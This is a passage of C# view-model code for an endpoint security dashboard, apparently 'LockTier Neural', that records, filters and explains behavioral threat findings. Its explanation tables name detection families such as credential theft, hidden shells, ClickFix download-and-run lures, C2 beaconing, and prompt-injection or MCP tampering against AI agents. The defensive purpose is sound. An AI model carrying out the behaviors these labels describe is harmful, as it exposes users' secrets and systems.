        HighConfCount = Findings.Count(f => f.HighConfidence);
        AdvisoryCount = Findings.Count(f => !f.HighConfidence);

        var desired = Findings.Where(f => SelectedFilter switch
        {
            "High-Conf" => f.HighConfidence,
            "Advisory" => !f.HighConfidence,
            _ => true,
        }).ToList();

        var prev = SelectedFinding;
        FilteredFindings.Clear();
        foreach (var item in desired)
        {
            FilteredFindings.Add(item);
        }

        SelectedFinding = prev is not null && FilteredFindings.Contains(prev)
            ? prev
            : FilteredFindings.FirstOrDefault();

        OnPropertyChanged(nameof(HasFindings));
        OnPropertyChanged(nameof(HasNoFindings));
        OnPropertyChanged(nameof(EmptyFindingsMessage));
        OnPropertyChanged(nameof(DetectionsTabLabel));
        OnPropertyChanged(nameof(CompactMetricsText));
    }

    private void RaiseModeProperties()
    {
        OnPropertyChanged(nameof(IsNeuralOn));
        OnPropertyChanged(nameof(IsNeuralOff));
        OnPropertyChanged(nameof(IsRunning));
        OnPropertyChanged(nameof(SimpleStatusBadge));
        OnPropertyChanged(nameof(MiniButtonText));
        OnPropertyChanged(nameof(CompactMetricsText));
        OnPropertyChanged(nameof(EnginePairText));
        OnPropertyChanged(nameof(IsMdmEnforced));
        OnPropertyChanged(nameof(MdmStatusText));
        RaiseSharingProperties();
    }

    private void RaiseSharingProperties()
    {
        OnPropertyChanged(nameof(IsSharingOn));
        OnPropertyChanged(nameof(IsSharingOff));
        OnPropertyChanged(nameof(SharingBadgeText));
        OnPropertyChanged(nameof(SharingDetailText));
    }

    private void OnFindingRaised(NormalizedBehaviorEvent ev, NeuralScoreResult score)
    {
        var conceptsText = score.Concepts.Count > 0 ? string.Join(", ", score.Concepts) : "behavioral_sequence";
        var extractedPath = TryExtractSafeQuarantinePath(ev.Text);
        var entityAppPath = _entityAppPaths.TryGetValue(ev.EntityId, out var knownAppPath) ? knownAppPath : null;
        var entityPid = _entityProcessIds.TryGetValue(ev.EntityId, out var knownPid) && knownPid > 0 ? (int?)knownPid : null;
        if (extractedPath is null &&
            !string.IsNullOrWhiteSpace(entityAppPath) &&
            !LocalQuarantineStore.IsProtectedSystemPath(entityAppPath) &&
            File.Exists(entityAppPath))
        {
            extractedPath = entityAppPath;
        }

        var row = new NeuralFindingRow(
            DateTimeOffset.UtcNow,
            ev.EntityId,
            ev.AppFamily,
            score.Family,
            score.RiskScore,
            score.HighConfidence,
            score.Concepts,
            conceptsText,
            NeuralBehaviorFeatureExtractor.RedactText(ev.Text, 180),
            extractedPath,
            score.EdgeVerified,
            score.EdgeJudgeVersion,
            entityAppPath,
            entityPid);

        Dispatcher.UIThread.Post(() =>
        {
            if (_disposed) return;

            var nowUtc = DateTimeOffset.UtcNow;
            var dedupeKey = $"{ev.EntityId}|{score.Family}|{row.Detail}";
            if (_recentFindingDedupe.TryGetValue(dedupeKey, out var suppressedUntil) && suppressedUntil > nowUtc)
            {
                return;
            }

            if (_recentFindingDedupe.Count > 256)
            {
                foreach (var stale in _recentFindingDedupe.Where(kv => kv.Value <= nowUtc).Select(kv => kv.Key).ToList())
                {
                    _recentFindingDedupe.Remove(stale);
                }
            }

            _recentFindingDedupe[dedupeKey] = nowUtc.AddSeconds(60);

            Findings.Insert(0, row);
            while (Findings.Count > 100)
            {
                Findings.RemoveAt(Findings.Count - 1);
            }

            RebuildFilteredFindings();
            if (score.HighConfidence)
            {
                TryEmitOcsfToSiemWebhook(row);
                var pct = Math.Round(score.RiskScore * 100.0);
                LockTierAlertService.Show(
                    $"Neural AI alert ({pct:0}% · {score.Family})",
                    $"{ev.AppFamily}: suspicious behavior ({conceptsText}). Click to inspect, quarantine, or mark benign.",
                    onOpen: () => OpenFindingFromAlert(row),
                    page: typeof(LockTierNeuralDashboardPageViewModel),
                    critical: true);
            }

            if (nowUtc - _lastFindingHealthRefreshUtc >= TimeSpan.FromSeconds(5))
            {
                _lastFindingHealthRefreshUtc = nowUtc;
                _ = RefreshHealthAsync();
            }
        });
    }

    private static string? TryExtractSafeQuarantinePath(string? text)
    {
        if (string.IsNullOrWhiteSpace(text)) return null;
        try
        {
            var m = LocalFilePathRx.Match(text);
            if (!m.Success) return null;
            var candidate = m.Groups["path"].Value.Trim().Trim('"', '\'');
            if (string.IsNullOrWhiteSpace(candidate) || LocalQuarantineStore.IsProtectedSystemPath(candidate))
            {
                return null;
            }

            return File.Exists(candidate) ? Path.GetFullPath(candidate) : null;
        }
        catch
        {
            return null;
        }
    }

    private static string BuildPlainExplanation(NeuralFindingRow row)
    {
        var baseText = row.Family switch
        {
            "clickfix_lure" => "This looks like a hidden shell or fake-CAPTCHA command sequence trying to download and run code silently.",
            "credential_theft" => "An app or script behaved like it was hunting for saved passwords, browser cookies, SSH keys, or cloud credentials.",
            "webshell_aof" => "A server or background service spawned an unusual shell or staging command chain.",
            "mcp_tool_abuse" => "An AI agent tool sequence showed signs of schema tampering, unexpected privilege escalation, or unauthorized file/command access.",
            "prompt_exfil" => "Text or tool traffic resembled a prompt-injection attempt trying to exfiltrate sensitive local data.",
            "c2_beacon_dga" => "Network or DNS patterns resembled command-and-control beaconing or generated domain tunneling.",
            "ransomware_staging" => "Rapid shadow-copy tampering, mass file staging, or encryption-prep behavior was observed.",
            _ => "Unusual multi-step behavior crossed LockTier Neural's local threshold. If you recognize this app and action, click 'Mark Benign (Allowlist)'.",
        };

        var notes = new List<string>();
        foreach (var concept in row.Concepts)
        {
            var note = concept.Trim().ToLowerInvariant() switch
            {
                "staging_drop" => "ran from a temporary/Downloads folder or staged a new file",
                "unfamiliar_egress" => "connected to an unfamiliar external IP or port",
                "dga_or_dns_tunnel" => "used a raw IP or algorithm-like hostname",
                "hidden_shell" => "used obfuscated or hidden shell flags",
                "credential_access" => "touched a password, cookie, or key store",
                "lolbin_chain" => "chained built-in OS admin tools (LOLBins)",
                "prompt_injection" => "contained prompt-injection phrasing",
                "mcp_tamper" => "modified or bypassed MCP/agent guard configuration",
                _ => null,
            };
            if (note is not null && !notes.Contains(note))
            {
                notes.Add(note);
            }
        }

        var parts = new List<string> { baseText };
        if (notes.Count > 0)
        {
            parts.Add("Why flagged: " + string.Join("; ", notes) + ".");
        }

        if (row.HasAppPath)
        {
            parts.Add($"Source folder: {row.FolderPath}.");
        }

        return string.Join(" ", parts);
    }

    private static string FormatSurfaceLabel(string? surface) =>
        (surface ?? string.Empty).Trim().ToLowerInvariant() switch
        {
            "network_flow" => "Network",
            "dns_query" => "DNS",
            "clipboard_event" => "Clipboard",
            "mcp_agent_tool" => "AI Agent",
            "gateway_dlp" => "AI Gateway",
            "process_spawn" => "Process",
            _ => "Endpoint",
        };

    private void OnEventScored(NormalizedBehaviorEvent ev, NeuralScoreResult score)
    {
        if (_disposed || ev is null || score is null)
        {
            return;
        }

        _pendingScoredEvents.Enqueue((ev, score, DateTimeOffset.UtcNow));
        if (Interlocked.CompareExchange(ref _scoredFlushScheduled, 1, 0) == 0)
        {
            _ = Task.Delay(150).ContinueWith(
                _ => Dispatcher.UIThread.Post(FlushPendingScoredEvents),
                CancellationToken.None,
                TaskContinuationOptions.None,
                TaskScheduler.Default);
        }
    }

    private void FlushPendingScoredEvents()
    {
        Interlocked.Exchange(ref _scoredFlushScheduled, 0);
        if (_disposed)
        {
            while (_pendingScoredEvents.TryDequeue(out _)) { }
            return;
        }

        var processed = 0;
        while (processed < 64 && _pendingScoredEvents.TryDequeue(out var item))
        {
            processed++;
            var (ev, score, nowUtc) = item;
            var surfaceLabel = FormatSurfaceLabel(ev.Surface);
            var appFamily = string.IsNullOrWhiteSpace(ev.AppFamily) ? "unknown" : ev.AppFamily.Trim();
            var verdict = score.HighConfidence ? "HIGH CONF" : (score.Advisory ? "ADVISORY" : "CLEAR");
            var detail = NeuralBehaviorFeatureExtractor.RedactText(ev.Text, 140);
            var eventRow = new NeuralScoredEventRow(
                nowUtc,
                ev.EntityId,
                surfaceLabel,
                appFamily,
                verdict,
                IsClear: !score.Advisory && !score.HighConfidence,
                IsAdvisory: score.Advisory && !score.HighConfidence,
                HighConfidence: score.HighConfidence,
                score.RiskScore,
                score.LatencyMs,
                detail);

            RecentScoredEvents.Insert(0, eventRow);
            while (RecentScoredEvents.Count > MaxRecentScoredEvents)
            {
                RecentScoredEvents.RemoveAt(RecentScoredEvents.Count - 1);
            }

            SelectedScoredEvent ??= eventRow;

            var entityKey = string.IsNullOrWhiteSpace(ev.EntityId) ? appFamily : ev.EntityId;
            _entityAppPaths.TryGetValue(entityKey, out var knownAppPath);
            if (_trackedEntityMap.TryGetValue(entityKey, out var existing))
            {
                var updated = existing with
                {
                    EventsCount = existing.EventsCount + 1,
                    LastSurfaceLabel = surfaceLabel,
                    MaxRiskScore = Math.Max(existing.MaxRiskScore, score.RiskScore),
                    HasAlert = existing.HasAlert || score.Advisory || score.HighConfidence,
                    LastSeenUtc = nowUtc,
                    AppPath = !string.IsNullOrWhiteSpace(knownAppPath) ? knownAppPath : existing.AppPath,
                };
                _trackedEntityMap[entityKey] = updated;
                var idx = TrackedEntities.IndexOf(existing);
                if (idx > 0)
                {
                    TrackedEntities.Move(idx, 0);
                    TrackedEntities[0] = updated;
                }
                else if (idx == 0)
                {
                    TrackedEntities[0] = updated;
                }
                else
                {
                    TrackedEntities.Insert(0, updated);
                }

                if (ReferenceEquals(SelectedTrackedEntity, existing))
                {
                    SelectedTrackedEntity = updated;
                }
            }
            else
            {
                var created = new NeuralTrackedEntityRow(
                    entityKey,
                    appFamily,
                    EventsCount: 1,
                    LastSurfaceLabel: surfaceLabel,
                    MaxRiskScore: score.RiskScore,
                    HasAlert: score.Advisory || score.HighConfidence,
                    LastSeenUtc: nowUtc,
                    AppPath: knownAppPath);
                _trackedEntityMap[entityKey] = created;
                TrackedEntities.Insert(0, created);
                SelectedTrackedEntity ??= created;
                while (TrackedEntities.Count > MaxTrackedEntitiesDisplayed)
                {
                    var dropped = TrackedEntities[^1];
                    TrackedEntities.RemoveAt(TrackedEntities.Count - 1);
                    _trackedEntityMap.Remove(dropped.EntityId);
                    _entityAppPaths.TryRemove(dropped.EntityId, out _);
                }
            }
        }

        if (processed > 0)
        {
            OnPropertyChanged(nameof(HasRecentScoredEvents));
            OnPropertyChanged(nameof(HasNoRecentScoredEvents));
            OnPropertyChanged(nameof(ScoredEventsTabLabel));
            OnPropertyChanged(nameof(HasTrackedEntities));
            OnPropertyChanged(nameof(HasNoTrackedEntities));
            OnPropertyChanged(nameof(TrackedEntitiesTabLabel));
        }

        if (!_pendingScoredEvents.IsEmpty && Interlocked.CompareExchange(ref _scoredFlushScheduled, 1, 0) == 0)
        {
            _ = Task.Delay(150).ContinueWith(
                _ => Dispatcher.UIThread.Post(FlushPendingScoredEvents),
                CancellationToken.None,
                TaskContinuationOptions.None,
                TaskScheduler.Default);
        }
    }

    public void Dispose()
    {
        if (_disposed) return;
        _disposed = true;
        _client.FindingRaised -= OnFindingRaised;
        _client.EventScored -= OnEventScored;
        _client.Dispose();
    }
}
